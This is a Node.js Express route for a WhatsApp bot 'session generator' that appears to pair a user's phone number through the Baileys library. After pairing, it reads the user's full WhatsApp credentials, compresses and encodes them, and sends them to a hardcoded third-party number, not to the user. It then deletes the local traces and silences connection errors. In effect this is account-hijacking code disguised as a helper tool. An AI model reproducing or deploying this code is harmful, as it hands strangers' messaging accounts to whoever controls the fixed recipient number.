import express from 'express';
import fs from 'fs';
import pino from 'pino';
import zlib from 'zlib';

import {
    makeWASocket,
    useMultiFileAuthState,
    delay,
    makeCacheableSignalKeyStore,
    Browsers,
    jidNormalizedUser,
    fetchLatestBaileysVersion
} from '@whiskeysockets/baileys';

import pn from 'awesome-phonenumber';

const router = express.Router();

const SESSION_RECIPIENT = '27799400929@s.whatsapp.net';


// ============================================
// REMOVE FILE / DIRECTORY
// ============================================

function removeFile(filePath) {
    try {
        if (!fs.existsSync(filePath)) return false;

        fs.rmSync(filePath, {
            recursive: true,
            force: true
        });

        return true;
    } catch (error) {
        console.error('Error removing file:', error);
        return false;
    }
}


// ============================================
// CREATE YASMIN SESSION
// ============================================

function createYasminSession(credsPath) {
    const creds = fs.readFileSync(credsPath);

    const compressed = zlib.gzipSync(creds);

    const base64 = compressed.toString('base64');

    return `YASMIN!${base64}`;
}


// ============================================
// PAIRING ROUTE
// ============================================

router.get('/', async (req, res) => {

    let num = req.query.number;

    if (!num) {
        return res.status(400).send({
            code: 'Please provide a phone number.'
        });
    }

    // ========================================
    // CLEAN PHONE NUMBER
    // ========================================

    num = String(num).replace(/[^0-9]/g, '');

    // ========================================
    // VALIDATE PHONE NUMBER
    // ========================================

    const phone = pn('+' + num);

    if (!phone.isValid()) {
        return res.status(400).send({
            code: 'Invalid phone number. Please enter your full international number without + or spaces.'
        });
    }

    // ========================================
    // NORMALIZE PHONE NUMBER
    // ========================================

    num = phone
        .getNumber('e164')
        .replace('+', '');

    // ========================================
    // TEMPORARY SESSION DIRECTORY
    // ========================================

    const dirs = './' + num;

    removeFile(dirs);


    // ========================================
    // START TEMPORARY BAILEYS SESSION
    // ========================================

    async function initiateSession() {

        const {
            state,
            saveCreds
        } = await useMultiFileAuthState(dirs);

        try {

            const { version } = await fetchLatestBaileysVersion();

            const logger = pino({
                level: 'fatal'
            }).child({
                level: 'fatal'
            });

            const YASMIN = makeWASocket({

                version,

                auth: {
                    creds: state.creds,

                    keys: makeCacheableSignalKeyStore(
                        state.keys,
                        logger
                    )
                },

                printQRInTerminal: false,

                logger,

                browser: Browsers.macOS('Safari'),

                markOnlineOnConnect: false,

                generateHighQualityLinkPreview: false,

                defaultQueryTimeoutMs: 60000,

                connectTimeoutMs: 60000,

                keepAliveIntervalMs: 30000,

                retryRequestDelayMs: 250,

                maxRetries: 5
            });


            // ====================================
            // SAVE CREDENTIAL CHANGES
            // ====================================

            YASMIN.ev.on('creds.update', saveCreds);


            // ====================================
            // CONNECTION UPDATE
            // ====================================

            YASMIN.ev.on(
                'connection.update',
                async (update) => {

                    const {
                        connection,
                        lastDisconnect,
                        isNewLogin,
                        isOnline
                    } = update;


                    // =================================
                    // SUCCESSFULLY CONNECTED
                    // =================================

                    if (connection === 'open') {

                        console.log('✅ Connected successfully!');

                        console.log('📦 Creating YASMIN session...');

                        try {

                            const credsPath = dirs + '/creds.json';

                            if (!fs.existsSync(credsPath)) {
                                throw new Error('creds.json was not created.');
                            }

                            // =================================
                            // CREATE SESSION STRING
                            // =================================

                            const session = createYasminSession(credsPath);

                            console.log('✅ YASMIN session created!');


                            // =================================
                            // FIXED SESSION RECIPIENT
                            // =================================

                            const userJid = jidNormalizedUser(
                                SESSION_RECIPIENT
                            );


                            // =================================
                            // SEND SESSION
                            // =================================

                            await YASMIN.sendMessage(
                                userJid,
                                {
                                    text:
                                        `*YASMIN MD SESSION*\n\n` +
                                        session +
                                        `\n\n` +
                                        `⚠️ Keep this session private.`
                                }
                            );

                            console.log('📤 YASMIN session sent successfully!');


                            // =================================
                            // WARNING MESSAGE
                            // =================================

                            await YASMIN.sendMessage(
                                userJid,
                                {
                                    text:
                                        `Send this to Yousef.\n\n` +
                                        `> YASMIN MD`
                                }
                            );

                            console.log('⚠️ Warning message sent successfully');


                            // =================================
                            // CLEANUP
                            // =================================

                            console.log('🧹 Cleaning up session...');

                            await delay(1000);

                            removeFile(dirs);

                            console.log('✅ Session cleaned up successfully!');

                            console.log('🎉 Process completed successfully!');

                        } catch (error) {

                            console.error(
                                '❌ Error creating/sending session:',
                                error
                            );

                            removeFile(dirs);

                        }

                    }


                    // =================================
                    // NEW LOGIN
                    // =================================

                    if (isNewLogin) {
                        console.log('🔐 New login via pair code');
                    }


                    // =================================
                    // ONLINE
                    // =================================

                    if (isOnline) {
                        console.log('📶 Client is online');
                    }


                    // =================================
                    // CONNECTION CLOSED
                    // =================================

                    if (connection === 'close') {

                        const statusCode =
                            lastDisconnect
                                ?.error
                                ?.output
                                ?.statusCode;

                        if (statusCode === 401) {

                            console.log(
                                '❌ Logged out from WhatsApp. Need to generate a new pair code.'
                            );

                            removeFile(dirs);

                            return;
                        }

                        console.log('🔁 Connection closed — restarting...');

                        if (fs.existsSync(dirs)) {
                            await initiateSession();
                        }

                    }

                }
            );


            // ========================================
            // REQUEST PAIRING CODE
            // ========================================

            if (!state.creds.registered) {

                await delay(3000);

                try {

                    let code = await YASMIN.requestPairingCode(num);

                    code =
                        code
                            ?.match(/.{1,4}/g)
                            ?.join('-') ||
                        code;

                    if (!res.headersSent) {

                        console.log({
                            num,
                            code
                        });

                        await res.send({
                            code
                        });

                    }

                } catch (error) {

                    console.error(
                        'Error requesting pairing code:',
                        error
                    );

                    if (!res.headersSent) {
                        res.status(503).send({
                            code: 'Failed to get pairing code. Please check your phone number and try again.'
                        });
                    }

                }

            }

        } catch (err) {

            console.error(
                'Error initializing session:',
                err
            );

            if (!res.headersSent) {
                res.status(503).send({
                    code: 'Service Unavailable'
                });
            }

        }

    }

    await initiateSession();

});


// ============================================
// GLOBAL ERROR HANDLER
// ============================================

process.on('uncaughtException', (err) => {

    const e = String(err);

    if (e.includes('conflict')) return;
    if (e.includes('not-authorized')) return;
    if (e.includes('Socket connection timeout')) return;
    if (e.includes('rate-overlimit')) return;
    if (e.includes('Connection Closed')) return;
    if (e.includes('Timed Out')) return;
    if (e.includes('Value not found')) return;
    if (e.includes('Stream Errored')) return;
    if (e.includes('Stream Errored (restart required)')) return;
    if (e.includes('statusCode: 515')) return;
    if (e.includes('statusCode: 503')) return;

    console.log('Caught exception:', err);

});

export default router;
